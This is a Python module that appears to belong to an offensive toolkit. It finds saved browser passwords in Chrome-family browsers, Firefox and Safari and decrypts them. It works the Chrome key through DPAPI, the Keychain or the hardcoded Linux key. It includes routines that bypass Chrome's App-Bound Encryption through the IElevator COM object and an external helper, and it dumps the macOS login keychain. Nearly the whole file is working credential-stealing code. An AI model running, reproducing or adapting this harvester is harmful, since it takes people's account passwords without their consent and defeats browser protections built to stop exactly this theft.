"""
Browser credential extraction.

Extracts saved passwords from:
  - Google Chrome / Chromium-based browsers (Edge, Brave, Opera, Vivaldi)
  - Mozilla Firefox
  - Apple Safari (macOS only, via Keychain)

Each browser stores passwords differently:
  - Chrome: ``Login Data`` SQLite DB, values encrypted with DPAPI (Win) or Keychain (macOS)
  - Firefox: ``logins.json`` + ``key4.db`` with NSS (PKCS#11) or PBE encryption
  - Safari: macOS Keychain (``security find-internet-password``)

Usage::

    from harvest.browser_creds import BrowserCredentialHarvester

    harvester = BrowserCredentialHarvester()
    creds = harvester.harvest_all()
    # [{"browser": "chrome", "url": "...", "username": "...",
    #   "password": "...", "profile": "Default"}]
"""

from __future__ import annotations

import base64
import contextlib
import json
import logging
import os
import platform
import shutil
import sqlite3
import subprocess
import tempfile
from dataclasses import dataclass, fields
from typing import Any

from utils.secure_string import SecureString

logger = logging.getLogger(__name__)


def _get_platform() -> str:
    return platform.system().lower()


def detect_chrome_abe(local_state_path: str) -> dict[str, Any]:
    """Detect Chrome App-Bound Encryption (ABE, Chrome 127+).

    ABE stores an ``app_bound_encrypted_key`` in ``Local State`` and encrypts
    cookies/passwords with a ``v20`` prefix.  Returns capability/status info
    without touching browser data.
    """
    info: dict[str, Any] = {
        "detected": False,
        "app_bound_key_present": False,
        "status": "none",
        "bypass_available": False,
        "bypass_methods": [],
    }
    if local_state_path and os.path.isfile(local_state_path):
        try:
            with open(local_state_path, encoding="utf-8") as handle:
                state = json.load(handle)
            os_crypt = state.get("os_crypt", {}) if isinstance(state, dict) else {}
            if isinstance(os_crypt, dict) and os_crypt.get("app_bound_encrypted_key"):
                info["detected"] = True
                info["app_bound_key_present"] = True
                info["status"] = "abe-protected"
        except (OSError, json.JSONDecodeError):
            pass

    if _get_platform() == "windows":
        for mod in ("comtypes", "win32com.client"):
            try:
                __import__(mod)
                info["bypass_methods"].append("com_elevator")
                break
            except Exception:
                continue
    helper = os.environ.get("AKL_CHROMELEVATOR_BIN") or shutil.which("chromelevator")
    if helper:
        info["bypass_methods"].append("chromelevator")
    info["bypass_available"] = bool(info["bypass_methods"])
    return info


def is_abe_encrypted(value: bytes | bytearray | memoryview | None) -> bool:
    """Return True when a Chrome encrypted value uses ABE (``v20`` prefix)."""
    if not value:
        return False
    raw = bytes(value)
    return raw[:3] == b"v20"


@dataclass
class Credential:
    browser: str
    url: str
    username: str
    password: SecureString
    profile: str = "Default"
    created: str = ""
    last_used: str = ""

    def to_dict(self, *, include_secrets: bool = False) -> dict[str, Any]:
        """Serialise to a plain dict.

        Parameters
        ----------
        include_secrets:
            When *False* (default), the ``password`` value is replaced with
            ``"***"``.  Pass *True* to include the real password.
        """
        d: dict[str, Any] = {}
        for f in fields(self):
            value = getattr(self, f.name)
            if isinstance(value, SecureString):
                d[f.name] = value.reveal() if include_secrets else "***"
            else:
                d[f.name] = value
        return d


class BrowserCredentialHarvester:
    """Extracts saved credentials from installed browsers.

    Parameters
    ----------
    config : dict, optional
        Configuration for the harvester.
    """

    def __init__(self, config: dict[str, Any] | None = None) -> None:
        self._platform = _get_platform()
        self._config = config or {}
        self._profiles_cache: list[tuple[str, str, str]] | None = None
        self._profiles_cache_time: float = 0.0
        self._include_secrets: bool = False

    def harvest_all(self, include_secrets: bool = False) -> list[dict[str, Any]]:
        """Harvest credentials from all detected browsers.

        Returns a list of credential dictionaries.  Secrets are masked unless
        *include_secrets* is True (operator-side harvest only).
        """
        self._include_secrets = bool(include_secrets)
        results: list[dict[str, Any]] = []

        # Chrome / Chromium-based
        try:
            results.extend(self._harvest_chrome())
        except Exception as exc:
            logger.debug("Chrome harvest failed: %s", exc)

        # Firefox
        try:
            results.extend(self._harvest_firefox())
        except Exception as exc:
            logger.debug("Firefox harvest failed: %s", exc)

        # Safari (macOS only)
        if self._platform == "darwin":
            try:
                results.extend(self._harvest_safari())
            except Exception as exc:
                logger.debug("Safari harvest failed: %s", exc)

        return results

    # ── Chrome / Chromium ────────────────────────────────────────────

    def _get_chrome_profiles(self) -> list[tuple[str, str, str]]:
        """Return (browser_name, profile_path, local_state_path) for Chromium browsers."""
        import time as _time

        now = _time.monotonic()
        if self._profiles_cache is not None and (now - self._profiles_cache_time) < 5.0:
            return self._profiles_cache
        profiles: list[tuple[str, str, str]] = []

        if self._platform == "darwin":
            support = "~/Library/Application Support"
            base_paths = {
                "chrome": os.path.expanduser(f"{support}/Google/Chrome"),
                "edge": os.path.expanduser(f"{support}/Microsoft Edge"),
                "brave": os.path.expanduser(f"{support}/BraveSoftware/Brave-Browser"),
                "opera": os.path.expanduser(f"{support}/com.operasoftware.Opera"),
                "vivaldi": os.path.expanduser(f"{support}/Vivaldi"),
            }
        elif self._platform == "linux":
            base_paths = {
                "chrome": os.path.expanduser("~/.config/google-chrome"),
                "chromium": os.path.expanduser("~/.config/chromium"),
                "edge": os.path.expanduser("~/.config/microsoft-edge"),
                "brave": os.path.expanduser("~/.config/BraveSoftware/Brave-Browser"),
                "opera": os.path.expanduser("~/.config/opera"),
                "vivaldi": os.path.expanduser("~/.config/vivaldi"),
            }
        elif self._platform == "windows":
            local = os.environ.get("LOCALAPPDATA", "")
            base_paths = {
                "chrome": os.path.join(local, "Google", "Chrome", "User Data"),
                "edge": os.path.join(local, "Microsoft", "Edge", "User Data"),
                "brave": os.path.join(local, "BraveSoftware", "Brave-Browser", "User Data"),
                "opera": os.path.join(
                    os.environ.get("APPDATA", ""), "Opera Software", "Opera Stable"
                ),
                "vivaldi": os.path.join(local, "Vivaldi", "User Data"),
            }
        else:
            return profiles

        for browser, base in base_paths.items():
            if not os.path.isdir(base):
                continue
            local_state = os.path.join(base, "Local State")
            # Find all profile directories (Default, Profile 1, Profile 2, ...)
            for entry in os.listdir(base):
                login_data = os.path.join(base, entry, "Login Data")
                if os.path.isfile(login_data):
                    profiles.append((browser, login_data, local_state))

        self._profiles_cache = profiles
        self._profiles_cache_time = now
        return profiles

    def _harvest_chrome(self) -> list[dict[str, Any]]:
        """Extract passwords from Chrome/Chromium Login Data SQLite databases."""
        results: list[dict[str, Any]] = []

        for browser, login_db_path, local_state_path in self._get_chrome_profiles():
            fd, tmp_name = tempfile.mkstemp(suffix=".db")
            os.close(fd)
            try:
                # Copy the database (it's locked by Chrome while running).
                # Also copy WAL/SHM sidecar files to avoid a stale snapshot.
                shutil.copy2(login_db_path, tmp_name)
                for suffix in ("-wal", "-shm"):
                    sidecar = login_db_path + suffix
                    if os.path.exists(sidecar):
                        shutil.copy2(sidecar, tmp_name + suffix)

                conn = sqlite3.connect(tmp_name)
                try:
                    conn.row_factory = sqlite3.Row
                    cursor = conn.cursor()

                    try:
                        cursor.execute(
                            "SELECT origin_url, username_value, password_value, "
                            "date_created, date_last_used FROM logins"
                        )
                    except sqlite3.OperationalError:
                        continue

                    # Get the decryption key + ABE detection
                    decrypt_key = self._get_chrome_decrypt_key(local_state_path)
                    abe_info = detect_chrome_abe(local_state_path)

                    profile_name = os.path.basename(os.path.dirname(login_db_path))

                    for row in cursor.fetchall():
                        url = row["origin_url"] or ""
                        username = row["username_value"] or ""
                        encrypted_pw = row["password_value"]

                        if not encrypted_pw or not username:
                            continue

                        abe_protected = is_abe_encrypted(encrypted_pw)
                        password = self._decrypt_chrome_password(
                            encrypted_pw, decrypt_key, local_state_path
                        )
                        if password or abe_protected:
                            password_value = (
                                password
                                if password
                                else ("[ABE-protected]" if self._include_secrets else "")
                            )
                            cred = Credential(
                                browser=browser,
                                url=url,
                                username=username,
                                password=SecureString.from_plain(password_value),
                                profile=profile_name,
                            )
                            record = cred.to_dict(include_secrets=self._include_secrets)
                            if abe_protected:
                                record["abe_protected"] = True
                                record["protection"] = "chrome_abe_v20"
                                record["abe_status"] = "decrypted" if password else "bypass_failed"
                                if not password and self._include_secrets:
                                    record["password"] = "[ABE-protected]"
                            if abe_info.get("detected"):
                                record["abe_detected"] = True
                            results.append(record)
                finally:
                    conn.close()

            except (PermissionError, sqlite3.OperationalError, OSError) as exc:
                logger.debug("Chrome profile harvest error (%s): %s", browser, exc)
            finally:
                with contextlib.suppress(OSError):
                    os.unlink(tmp_name)

        return results

    def _get_chrome_decrypt_key(self, local_state_path: str) -> bytes | None:
        """Extract the Chrome encryption key from Local State."""
        if not os.path.isfile(local_state_path):
            return None

        try:
            with open(local_state_path, encoding="utf-8") as f:
                local_state = json.load(f)

            encrypted_key_b64 = local_state.get("os_crypt", {}).get("encrypted_key", "")
            if not encrypted_key_b64:
                return None

            encrypted_key = base64.b64decode(encrypted_key_b64)
            # Remove DPAPI prefix "DPAPI" (5 bytes)
            encrypted_key = encrypted_key[5:]

            if self._platform == "windows":
                return self._dpapi_decrypt(encrypted_key)
            elif self._platform == "darwin":
                return self._macos_keychain_chrome_key()
            elif self._platform == "linux":
                # Linux Chrome uses a hardcoded key or secretstorage
                return self._linux_chrome_key()

        except Exception as exc:
            logger.debug("Failed to get Chrome decrypt key: %s", exc)

        return None

    def _decrypt_chrome_password(
        self,
        encrypted: bytes,
        key: bytes | None,
        local_state_path: str = "",
    ) -> str:
        """Decrypt a Chrome encrypted password/cookie value."""
        if not encrypted:
            return ""

        try:
            # Chrome 127+ App-Bound Encryption (v20 prefix)
            if encrypted[:3] == b"v20":
                return self._decrypt_chrome_abe(encrypted, local_state_path)

            # Chrome v80+ uses AES-256-GCM with a "v10"/"v11" prefix
            if encrypted[:3] in (b"v10", b"v11"):
                if key is None:
                    return ""
                nonce = encrypted[3:15]  # 12-byte nonce
                ciphertext = encrypted[15:]  # rest is ciphertext + tag

                try:
                    from cryptography.hazmat.primitives.ciphers.aead import AESGCM

                    aes = AESGCM(key)
                    decrypted = aes.decrypt(nonce, ciphertext, None)
                    return decrypted.decode("utf-8", errors="replace")
                except ImportError:
                    return ""
                except Exception:
                    return ""

            # Older Chrome versions (pre-v80) — DPAPI on Windows, plain on others
            if self._platform == "windows":
                legacy_decrypted = self._dpapi_decrypt(encrypted)
                if legacy_decrypted:
                    return legacy_decrypted.decode("utf-8", errors="replace")
            else:
                # On Linux/macOS pre-v80, passwords may be stored with simple encryption
                return ""

        except Exception:
            pass

        return ""

    def decrypt_chrome_cookie(self, encrypted: bytes, local_state_path: str = "") -> str:
        """Decrypt a Chrome cookie ``encrypted_value`` (v10/v11/DPAPI/v20 ABE)."""
        key = self._get_chrome_decrypt_key(local_state_path)
        return self._decrypt_chrome_password(encrypted, key, local_state_path)

    def decrypt_abe_payload(self, encrypted: bytes, local_state_path: str = "") -> str:
        """Attempt the ABE bypass path for a v20-prefixed value."""
        return self._decrypt_chrome_abe(encrypted, local_state_path)

    def _decrypt_chrome_abe(self, encrypted: bytes, local_state_path: str = "") -> str:
        """Chrome App-Bound Encryption bypass path (COM IElevator first).

        Tries the ChromElevator-style ``IElevator::DecryptData`` COM object,
        then an external ``chromelevator`` helper if configured.  Failures are
        reported by callers as ``ABE-protected`` rather than silently dropped.
        """
        if not encrypted:
            return ""
        for method in (self._abe_bypass_com, self._abe_bypass_external):
            try:
                plain = method(encrypted, local_state_path)
            except Exception as exc:
                logger.debug("ABE bypass %s failed: %s", method.__name__, exc)
                plain = None
            if plain:
                if isinstance(plain, bytes):
                    return plain.decode("utf-8", errors="replace")
                return str(plain)
        return ""

    @staticmethod
    def _abe_bypass_com(encrypted: bytes, local_state_path: str = "") -> str:
        """Attempt IElevator COM injection on Windows (ChromElevator-style)."""
        if _get_platform() != "windows":
            return ""
        clsid = "{A949CB4E-C4F9-44C4-B218-799A5B6A1C3D}"
        try:
            import win32com.client  # type: ignore[import-untyped]

            elevator = win32com.client.Dispatch(clsid)
        except Exception:
            try:
                import comtypes.client  # type: ignore[import-untyped]

                elevator = comtypes.client.CreateObject(clsid, dynamic=True)
            except Exception:
                return ""
        b64 = base64.b64encode(encrypted).decode("ascii")
        for level in (1, 0):
            for arg in ((level, b64), (b64,)):
                try:
                    result = elevator.DecryptData(*arg)
                    if isinstance(result, bytes):
                        return result.decode("utf-8", errors="replace")
                    if isinstance(result, str) and result:
                        return result
                except Exception:
                    continue
        return ""

    @staticmethod
    def _abe_bypass_external(encrypted: bytes, local_state_path: str = "") -> str:
        """Use an external Chromelevator-compatible helper if configured."""
        helper = os.environ.get("AKL_CHROMELEVATOR_BIN") or shutil.which("chromelevator")
        if not helper:
            return ""
        b64 = base64.b64encode(encrypted).decode("ascii")
        for args in (
            [helper, "decrypt-data", b64],
            [helper, "-d", b64],
            [helper, b64],
        ):
            try:
                proc = subprocess.run(args, capture_output=True, text=True, timeout=15)
            except Exception:
                continue
            if proc.returncode == 0 and proc.stdout.strip():
                return proc.stdout.strip()
        return ""

    @staticmethod
    def _dpapi_decrypt(data: bytes) -> bytes | None:
        """Decrypt data using Windows DPAPI (CryptUnprotectData)."""
        try:
            import ctypes
            import ctypes.wintypes

            class DataBlob(ctypes.Structure):
                _fields_ = [
                    ("cbData", ctypes.wintypes.DWORD),
                    ("pbData", ctypes.POINTER(ctypes.c_char)),
                ]

            p = ctypes.create_string_buffer(data, len(data))
            blob_in = DataBlob(len(data), ctypes.cast(p, ctypes.POINTER(ctypes.c_char)))
            blob_out = DataBlob()

            if ctypes.windll.crypt32.CryptUnprotectData(
                ctypes.byref(blob_in), None, None, None, None, 0, ctypes.byref(blob_out)
            ):
                result = ctypes.string_at(blob_out.pbData, blob_out.cbData)
                ctypes.windll.kernel32.LocalFree(blob_out.pbData)
                return result
        except Exception:
            pass
        return None

    @staticmethod
    def _macos_keychain_chrome_key() -> bytes | None:
        """Get Chrome Safe Storage key from macOS Keychain."""
        try:
            result = subprocess.run(
                ["security", "find-generic-password", "-s", "Chrome Safe Storage", "-w"],
                capture_output=True,
                text=True,
                timeout=10,
            )
            if result.returncode == 0:
                key_password = result.stdout.strip()
                # Derive the actual AES key using PBKDF2
                from cryptography.hazmat.primitives import hashes
                from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

                kdf = PBKDF2HMAC(
                    algorithm=hashes.SHA1(),
                    length=16,
                    salt=b"saltysalt",
                    iterations=1003,
                )
                return kdf.derive(key_password.encode("utf-8"))
        except Exception:
            pass
        return None

    @staticmethod
    def _linux_chrome_key() -> bytes | None:
        """Get Chrome encryption key on Linux (from GNOME keyring or fallback)."""
        try:
            # Try secretstorage (GNOME Keyring / KDE Wallet)
            import secretstorage

            bus = secretstorage.dbus_init()
            collection = secretstorage.get_default_collection(bus)
            for item in collection.get_all_items():
                if item.get_label() == "Chrome Safe Storage":
                    key_password = item.get_secret().decode("utf-8")
                    from cryptography.hazmat.primitives import hashes
                    from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

                    # Chrome on Linux uses 1 iteration (not 1003 like macOS)
                    # per Chromium source: components/os_crypt/os_crypt_linux.cc
                    kdf = PBKDF2HMAC(
                        algorithm=hashes.SHA1(),
                        length=16,
                        salt=b"saltysalt",
                        iterations=1,
                    )
                    return kdf.derive(key_password.encode("utf-8"))
        except Exception:
            pass

        # Fallback: hardcoded key used by Chrome on Linux without keyring
        # Chrome uses password "peanuts" with 1 iteration when no keyring available
        try:
            from cryptography.hazmat.primitives import hashes
            from cryptography.hazmat.primitives.kdf.pbkdf2 import PBKDF2HMAC

            kdf = PBKDF2HMAC(
                algorithm=hashes.SHA1(),
                length=16,
                salt=b"saltysalt",
                iterations=1,
            )
            return kdf.derive(b"peanuts")
        except Exception:
            pass
        return None

    # ── Firefox ──────────────────────────────────────────────────────

    def _get_firefox_profiles(self) -> list[str]:
        """Return paths to all Firefox profile directories."""
        if self._platform == "darwin":
            bases = [os.path.expanduser("~/Library/Application Support/Firefox/Profiles")]
        elif self._platform == "linux":
            bases = [
                os.path.expanduser("~/.mozilla/firefox"),
                os.path.expanduser("~/snap/firefox/common/.mozilla/firefox"),
                os.path.expanduser("~/.var/app/org.mozilla.firefox/.mozilla/firefox"),
            ]
        elif self._platform == "windows":
            bases = [os.path.join(os.environ.get("APPDATA", ""), "Mozilla", "Firefox", "Profiles")]
        else:
            return []

        profiles = []
        for base in bases:
            if not os.path.isdir(base):
                continue
            for entry in os.listdir(base):
                profile_dir = os.path.join(base, entry)
                if os.path.isdir(profile_dir) and os.path.isfile(
                    os.path.join(profile_dir, "logins.json")
                ):
                    profiles.append(profile_dir)
        return profiles

    def _harvest_firefox(self) -> list[dict[str, Any]]:
        """Extract passwords from Firefox logins.json.

        Firefox encrypts passwords using NSS (Network Security Services).
        For a non-invasive approach, we extract the encrypted values and
        attempt decryption via the ``nss`` library or the ``security`` CLI.
        """
        results: list[dict[str, Any]] = []

        for profile_dir in self._get_firefox_profiles():
            try:
                logins_file = os.path.join(profile_dir, "logins.json")
                with open(logins_file, encoding="utf-8") as f:
                    data = json.load(f)

                logins = data.get("logins", [])
                profile_name = os.path.basename(profile_dir)

                for login in logins:
                    url = login.get("hostname", "") or login.get("origin", "")
                    enc_username = login.get("encryptedUsername", "")
                    enc_password = login.get("encryptedPassword", "")

                    # Attempt decryption
                    username = self._firefox_decrypt(profile_dir, enc_username)
                    password = self._firefox_decrypt(profile_dir, enc_password)

                    # If decryption fails, store a safe placeholder (no ciphertext content)
                    if username is None:
                        username = "[encrypted]"
                    if password is None:
                        password = "[encrypted]"

                    cred = Credential(
                        browser="firefox",
                        url=url,
                        username=username,
                        password=SecureString.from_plain(password),
                        profile=profile_name,
                    )
                    results.append(cred.to_dict(include_secrets=self._include_secrets))

            except (PermissionError, sqlite3.OperationalError, OSError) as exc:
                logger.debug("Firefox profile harvest error: %s", exc)

        return results

    @staticmethod
    def _firefox_decrypt(profile_dir: str, encrypted_b64: str) -> str | None:
        """Attempt to decrypt a Firefox encrypted value.

        Uses NSS library if available, falls back to returning None.
        Firefox uses 3DES-CBC or AES-256-CBC depending on version,
        with the key stored in key4.db (PKCS#11 slot).
        """
        if not encrypted_b64:
            return ""

        try:
            # Try using the nss library via ctypes
            # This is platform-specific and may not always work
            base64.b64decode(encrypted_b64)

            # Parse the ASN.1 structure to get the actual encrypted data
            # Firefox uses a SEQUENCE { OID, SEQUENCE { IV, OCTET STRING } }
            # For now, if we can't decrypt, return None
            # Full NSS decryption requires loading the NSS DB from the profile
            return None

        except Exception:
            return None

    # ── Safari (macOS only) ──────────────────────────────────────────

    def _harvest_safari(self) -> list[dict[str, Any]]:
        """Extract passwords from macOS Keychain (Safari stores passwords there).

        Uses the ``security`` command-line tool to query internet passwords.
        Note: This may trigger a macOS permission dialog.
        """
        results: list[dict[str, Any]] = []

        try:
            # List all internet password entries
            keychain = os.path.expanduser("~/Library/Keychains/login.keychain-db")
            result = subprocess.run(
                ["security", "dump-keychain", keychain],
                capture_output=True,
                text=True,
                timeout=30,
            )

            if result.returncode != 0:
                return results

            # Parse the output for internet password entries
            current_entry: dict[str, str] = {}
            for line in result.stdout.splitlines():
                line = line.strip()
                if line.startswith("keychain:"):
                    if current_entry.get("server") and current_entry.get("account"):
                        cred = Credential(
                            browser="safari",
                            url=current_entry.get("server", ""),
                            username=current_entry.get("account", ""),
                            password=SecureString.from_plain(
                                current_entry.get("password", "[keychain-protected]")
                            ),
                            profile="login",
                        )
                        results.append(cred.to_dict(include_secrets=self._include_secrets))
                    current_entry = {}
                elif '"svce"' in line or '"srvr"' in line:
                    # Server/service name
                    parts = line.split("=", 1)
                    if len(parts) == 2:
                        val = parts[1].strip().strip('"').strip("0x").strip()
                        if "srvr" in line:
                            current_entry["server"] = val
                elif '"acct"' in line:
                    parts = line.split("=", 1)
                    if len(parts) == 2:
                        current_entry["account"] = parts[1].strip().strip('"')
                elif line.startswith("data:") or line.startswith('"data"'):
                    # Password data
                    parts = line.split("=", 1)
                    if len(parts) == 2:
                        current_entry["password"] = parts[1].strip().strip('"')

            # Don't forget the last entry
            if current_entry.get("server") and current_entry.get("account"):
                cred = Credential(
                    browser="safari",
                    url=current_entry.get("server", ""),
                    username=current_entry.get("account", ""),
                    password=SecureString.from_plain(
                        current_entry.get("password", "[keychain-protected]")
                    ),
                    profile="login",
                )
                results.append(cred.to_dict(include_secrets=self._include_secrets))

        except (PermissionError, sqlite3.OperationalError, OSError) as exc:
            logger.debug("Safari harvest error: %s", exc)

        return results

    # ── Status ───────────────────────────────────────────────────────

    def get_detected_browsers(self) -> list[str]:
        """Return list of browser names that have credential stores on this system."""
        browsers: list[str] = []
        for browser, _, _ in self._get_chrome_profiles():
            if browser not in browsers:
                browsers.append(browser)
        if self._get_firefox_profiles():
            browsers.append("firefox")
        if self._platform == "darwin":
            browsers.append("safari")
        return browsers
